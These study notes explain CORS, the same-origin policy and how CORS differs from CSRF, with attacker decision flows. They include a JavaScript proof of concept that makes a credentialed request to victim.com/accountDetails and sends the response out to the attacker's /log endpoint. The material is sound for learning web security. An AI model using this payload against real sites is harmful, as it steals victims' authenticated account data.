# CORS - Cross Origin Resource Sharing

What is CORS?

CORS is a browser mechanism that selectively relaxes the same-origin policy to allow controlled cross-origin access to resources.

**CORS**

- **CORS = Cross-Origin Resource Sharing**.
- Browser mechanism for controlling access to resources located on another origin.
- Extends and adds flexibility to the **Same-Origin Policy (SOP)**.
- Uses HTTP headers to define:
    - Which origins are trusted.
    - Whether authenticated cross-origin access is permitted.
    - Other cross-origin access properties.
- Poorly configured CORS can enable **cross-domain attacks**.
- **CORS is not a protection against CSRF.**

**SOP**

- SOP is a restrictive browser security mechanism.
- It limits how a website interacts with resources from a different origin.
- It generally allows a domain to **send requests** to other domains.
- However, it generally prevents the initiating domain from **accessing the responses** from those cross-origin requests.

**CORS is not a protection against cross-origin attacks such as cross-site request forgery (CSRF).**

**CORS** 

```jsx
Can attacker control Origin?
        ↓
Does server reflect/allow it?
        ↓
Are credentials allowed?
        ↓
Can attacker READ sensitive response data?
```

**CSRF**

```jsx
Can attacker trigger the request?
        ↓
Are victim credentials automatically included?
        ↓
Does the request change state?
        ↓
Is there effective CSRF protection?
```

### **Vulnerabilities arising from CORS configuration issues**

1. **Server-generated ACAO header from client-specified Origin header**
    1. JavaScript sends a credentialed cross-origin request, reads the response if CORS permits it, then appends the response body to a URL using string concatenation.
        
        ```jsx
        var req = new XMLHttpRequest();
        req.onload = reqListener;
        req.open('get','https://victim.com/accountDetails',true);
        req.withCredentials = true;
        req.send();
        
        function reqListener() {
            location='/log?key='+this.responseText;
        };
        ```
        
        How it Works;
        
        ```jsx
        1. new XMLHttpRequest() — creates an HTTP request object.
        2. req.onload = reqListener — runs the callback when the response loads.
        3. req.open('get', URL, true) — configures an asynchronous GET request.
        4. req.withCredentials = true — allows credentials to accompany the cross-origin request, subject to browser policies.
        5. req.send() — sends the request.
        6. this.responseText — contains the complete response body as a string.
        7. '/log?key=' + this.responseText — concatenates the URL prefix with the response body.
        8. location = ... — navigates the browser to the resulting URL.
        ```
        
        Note: 
        
        - `/log` is a relative URL.
        - It resolves against the origin of the page running the script.
